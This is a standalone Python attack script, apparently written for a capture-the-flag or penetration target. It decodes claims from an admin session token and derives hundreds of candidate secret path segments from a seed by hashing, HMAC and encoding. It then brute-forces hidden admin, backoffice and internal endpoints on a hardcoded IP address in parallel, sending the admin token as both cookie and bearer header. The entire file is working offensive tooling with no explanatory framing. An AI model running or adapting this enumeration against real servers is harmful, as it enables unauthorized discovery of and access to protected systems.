import hashlib,hmac,base64,time,urllib.request,urllib.error,json,concurrent.futures
B="http://20.207.193.56:8796"
ADMIN=open('admin_token.txt').read().strip()
claims=json.loads(base64.urlsafe_b64decode(ADMIN.split('.')[1]+'='*(-len(ADMIN.split('.')[1])%4)))
SIG=claims["adm_sig"]; email=claims["email"]; seed="73c67bc2180e1e64bcbcbf33331b427a"
der=hashlib.sha256(f"renderer-preview-seed:continuum-2026.12-ga:{seed}".encode()).hexdigest()
vals=set()
for x in [seed, der, SIG, email, hashlib.sha256(seed.encode()).hexdigest(), hashlib.md5(seed.encode()).hexdigest(), hashlib.sha1(seed.encode()).hexdigest()]:
    vals.add(x)
    for n in [4,6,8,10,12,14,16,20,24,32]: vals.add(x[:n])
for a,m in [(seed,"room"),("room",seed),(seed,"decisions"),("decisions",seed),(seed,"backoffice"),("backoffice",seed),(seed,"admin"),("admin",seed),(seed,"adm_sig"),("adm_sig",seed),(der,"room"),("room",der),(der,"decisions"),("decisions",der),(der,"backoffice"),("backoffice",der),(SIG,"room"),("room",SIG),(SIG,"decisions"),("decisions",SIG),(SIG,"backoffice"),("backoffice",SIG),(seed,"room4"),("seed",seed),(email,"room"),("room",email)]:
    for h in [hmac.new(a.encode(),m.encode(),hashlib.sha256).hexdigest(), hashlib.sha256((a+":"+m).encode()).hexdigest(), hashlib.sha256((m+":"+a).encode()).hexdigest(), hmac.new(m.encode(),a.encode(),hashlib.sha256).hexdigest()]:
        vals.add(h); vals.add(h[:8]); vals.add(h[:16])
vals.add(base64.urlsafe_b64encode(seed.encode()).decode().rstrip("="))
vals.add(base64.b32encode(seed.encode()).decode().lower().rstrip("="))
vals.add(base64.urlsafe_b64encode(bytes.fromhex(seed)).decode().rstrip("="))
vals={v for v in vals if len(v)>=4}
prefixes=["/room/","/api/room/","/decisions/","/api/decisions/","/backoffice/","/api/backoffice/","/api/internal/","/admin/","/api/admin/","/api/v1/","/internal/","/ops/","/console/","/backoffice/admin/","/backoffice/room/","/api/backoffice/room/","/api/backoffice/decisions/"]
paths=sorted(set(p+v for p in prefixes for v in vals))
print("vals",len(vals),"paths",len(paths),flush=True)
def get(p):
    req=urllib.request.Request(B+p,headers={"Cookie":"ct_session="+ADMIN,"Authorization":"Bearer "+ADMIN})
    for _ in range(2):
        try:
            with urllib.request.urlopen(req,timeout=12) as r: return p,r.status,r.read(200)
        except urllib.error.HTTPError as e: return p,e.code,e.read(200)
        except Exception: time.sleep(0.3)
    return p,-1,b""
with concurrent.futures.ThreadPoolExecutor(max_workers=24) as ex:
    for p,st,b in ex.map(get,paths):
        if st!=-1 and st!=404 and b"404 Not Found" not in b:
            print("HIT",st,p,repr(b[:150]),flush=True)
print("DONE",flush=True)
